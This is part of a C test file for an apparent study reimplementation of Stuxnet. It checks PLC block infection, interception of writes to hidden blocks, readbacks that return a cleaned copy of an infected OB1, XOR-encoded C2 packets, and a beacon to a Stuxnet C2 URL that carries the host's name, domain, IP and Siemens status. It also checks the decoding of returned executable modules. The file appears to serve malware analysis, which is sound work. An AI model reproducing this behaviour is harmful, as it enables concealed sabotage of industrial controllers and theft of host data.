        CHECK(strcmp(names[i], "~hidden") != 0);
        CHECK(strcmp(names[i], expected_names[i]) == 0);
    }
}

static void test_plc_proxy_atomic(void)
{
    stux_plc plc;
    uint8_t before[sizeof plc];
    const stux_plc_block *backing = NULL;

    stux_plc_init(&plc);
    plc.count = STUX_PLC_MAX_BLOCKS - 18u;
    memcpy(before, &plc, sizeof(before));
    CHECK(!stux_plc_infect_ab(&plc, STUX_PROFILE_A));
    CHECK(memcmp(&plc, &before, sizeof(plc)) == 0);

    stux_plc_init(&plc);
    plc.count = STUX_PLC_MAX_BLOCKS - 19u;
    REQUIRE(stux_plc_infect_ab(&plc, STUX_PROFILE_A));
    CHECK(plc.count == STUX_PLC_MAX_BLOCKS);
    memcpy(before, &plc, sizeof(before));
    REQUIRE(stux_plc_infect_ab(&plc, STUX_PROFILE_A));
    CHECK(memcmp(&plc, &before, sizeof(plc)) == 0);

    CHECK(stux_s7blk_write(&plc, "FC1865") ==
          STUX_WRITE_HIDDEN_INTERCEPTED);
    CHECK(stux_s7blk_write(&plc, "FC1869") ==
          STUX_WRITE_HIDDEN_INTERCEPTED);
    CHECK(stux_s7blk_write(&plc, "DB890") ==
          STUX_WRITE_HIDDEN_INTERCEPTED);
    CHECK(memcmp(&plc, before, sizeof(plc)) == 0);
    REQUIRE(stux_s7blk_read(&plc, "OB1", &backing) ==
            STUX_READ_OK_CLEANED_ON_THE_FLY);
    REQUIRE(backing != NULL);
    CHECK(backing->infected_ob);
}

static void test_c2(void)
{
    stux_config cfg;
    stux_host_report host = { 0 };
    uint8_t payload[STUX_C2_STUDY_PACKET_MAX];
    uint8_t packet[STUX_C2_STUDY_PACKET_MAX];
    char query[STUX_C2_STUDY_QUERY_MAX];
    uint8_t response[64];
    uint8_t plain[64];
    uint8_t module[] = { 0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00 };
    stux_c2_response decoded;
    uint8_t buf[70];
    uint8_t copy[70];

    for (size_t i = 0; i < sizeof(buf); ++i) {
        buf[i] = (uint8_t)(i * 7u + 3u);
    }
    memcpy(copy, buf, sizeof(buf));
    stux_xor_repeating(buf, sizeof(buf), stux_c2_request_key,
                       sizeof(stux_c2_request_key));
    CHECK(memcmp(buf, copy, sizeof(buf)) != 0);
    stux_xor_repeating(buf, sizeof(buf), stux_c2_request_key,
                       sizeof(stux_c2_request_key));
    CHECK(memcmp(buf, copy, sizeof(buf)) == 0);

    stux_config_defaults(&cfg);
    cfg.sequence_id = 0x12345678u;
    cfg.field_14 = 1u;
    cfg.report_source = 0x11223344u;
    memcpy(cfg.s7p_path, "c:\\a\\1.zip:\\proj.s7p",
           sizeof("c:\\a\\1.zip:\\proj.s7p"));
    host.os_major = 5u;
    host.os_minor = 1u;
    host.os_sp_major = 3u;
    host.suite_mask = 0x0100u;
    host.siemens_present = true;
    host.computer_name = "SLIDE-7";
    host.domain_name = "PLANT";
    host.ipv4[0] = stux_ipv4_from_octets(192u, 168u, 10u, 20u);

    const size_t payload_len = stux_c2_build_payload(
        &cfg, &host, payload, sizeof(payload));
    REQUIRE(payload_len > 30u);
    CHECK(payload[0] == 0xfeu); /* fixed byte 1 XOR 0xFF */
    CHECK(payload[5] == 0xdfu); /* part-1 length 32 XOR 0xFF */
    CHECK(payload[0x11] == 0xf7u); /* Siemens 0x08 XOR 0xFF */
    CHECK((payload[5] ^ 0xffu) < payload_len);

    const size_t packet_len = stux_c2_build_packet(
        &cfg, &host, packet, sizeof(packet));
    REQUIRE(packet_len == payload_len + STUX_C2_PACKET_HEADER_LEN);
    CHECK(packet[0] == 1u && packet[1] == 0u);
    CHECK(packet[0x1a] == 0xC0u && packet[0x1b] == 0xA8u &&
          packet[0x1c] == 0x0Au && packet[0x1d] == 0x14u);
    CHECK((packet[0x1e] ^ stux_c2_request_key[0]) == payload[0]);

    const size_t query_len = stux_c2_build_query(
        &cfg, 0u, &host, query, sizeof(query));
    CHECK(query_len > 0u);
    CHECK(strncmp(query, "http://www.mypremierfutbol.com/index.php?data=",
                  strlen("http://www.mypremierfutbol.com/index.php?data=")) == 0);
    CHECK(strlen(query) == query_len);
    CHECK(stux_c2_build_query(&cfg, 0u, &host, query, 20u) == 0u);
    CHECK(query[0] == '\0');
    host.siemens_present = false;
    REQUIRE(stux_c2_build_payload(&cfg, &host, payload, sizeof(payload)) > 0u);
    CHECK(payload[0x11] == 0xffu);

    const size_t response_len = stux_c2_build_response(
        1u, module, sizeof(module), response, sizeof(response));
    REQUIRE(response_len == 5u + sizeof(module));
    REQUIRE(stux_c2_decode_response(response, response_len, plain,
                                    sizeof(plain), &decoded));
    CHECK(decoded.command == 1u);
    CHECK(decoded.module_size == sizeof(module));
    REQUIRE(decoded.module != NULL);
    CHECK(memcmp(decoded.module, module, sizeof(module)) == 0);
    CHECK(!stux_c2_decode_response(response, 4u, plain, sizeof(plain),
                                   &decoded));
    CHECK(stux_c2_build_response(2u, module, sizeof(module),
                                 response, sizeof(response)) == 0u);
}

static void test_c2_boundaries(void)
{
    stux_config cfg;
    stux_host_report host = { 0 };
    stux_c2_response decoded;
    uint8_t payload[STUX_C2_STUDY_PACKET_MAX];
    uint8_t encoded[8] = { 0u };
    uint8_t plain[8];
    char query[STUX_C2_STUDY_QUERY_MAX];

    stux_config_defaults(&cfg);
    memset(cfg.s7p_path, 'X', sizeof(cfg.s7p_path));
    CHECK(stux_c2_build_payload(&cfg, &host, payload, sizeof(payload)) == 0u);

    stux_config_defaults(&cfg);
    memcpy(cfg.c2_host_1, "c2-a.invalid", sizeof("c2-a.invalid"));
    CHECK(stux_c2_build_query(&cfg, 0u, &host, query, sizeof(query)) > 0u);

    stux_config_defaults(&cfg);
    memset(cfg.c2_host_1, 'X', sizeof(cfg.c2_host_1));
    memset(query, 'Q', sizeof(query));
    CHECK(stux_c2_build_query(&cfg, 0u, &host, query, sizeof(query)) == 0u);
    CHECK(query[0] == '\0');

    memset(&decoded, 0x5a, sizeof(decoded));
    memset(plain, 0xa5, sizeof(plain));
    CHECK(!stux_c2_decode_response(encoded, 4u, plain, sizeof(plain), &decoded));
    CHECK(decoded.module == NULL);
    CHECK(decoded.module_size == 0u);
    CHECK(decoded.command == 0u);
    CHECK(plain[0] == 0xa5u);

    memset(encoded, 0, sizeof(encoded));
    encoded[4] = 2u;
    stux_xor_repeating(encoded, 5u, stux_c2_response_key,
                       sizeof(stux_c2_response_key));
    memset(&decoded, 0x5a, sizeof(decoded));
    CHECK(!stux_c2_decode_response(encoded, 5u, plain, sizeof(plain), &decoded));
    CHECK(decoded.module == NULL && decoded.module_size == 0u &&
          decoded.command == 0u);

    memset(encoded, 0, sizeof(encoded));
    put32(encoded, 1u);
    stux_xor_repeating(encoded, 5u, stux_c2_response_key,
                       sizeof(stux_c2_response_key));
    memset(&decoded, 0x5a, sizeof(decoded));
    CHECK(!stux_c2_decode_response(encoded, 5u, plain, sizeof(plain), &decoded));
    CHECK(decoded.module == NULL && decoded.module_size == 0u &&
          decoded.command == 0u);
}

int main(void)
{
    test_dossier_transcription();
    test_reconstructed_conventions();
    test_config_and_time();
    test_rootkit_and_usb();
    test_fingerprint_and_dp();
    test_dp_frame_units();
    test_sequence_ab();
    test_sequence_c();
    test_catalog();
    test_plc_proxy();
    test_plc_proxy_atomic();
    test_c2();
    test_c2_boundaries();

    if (failures != 0u) {
        fprintf(stderr, "%u check(s) failed\n", failures);
        return 1;
    }
    puts("all study checks passed");
    return 0;
}
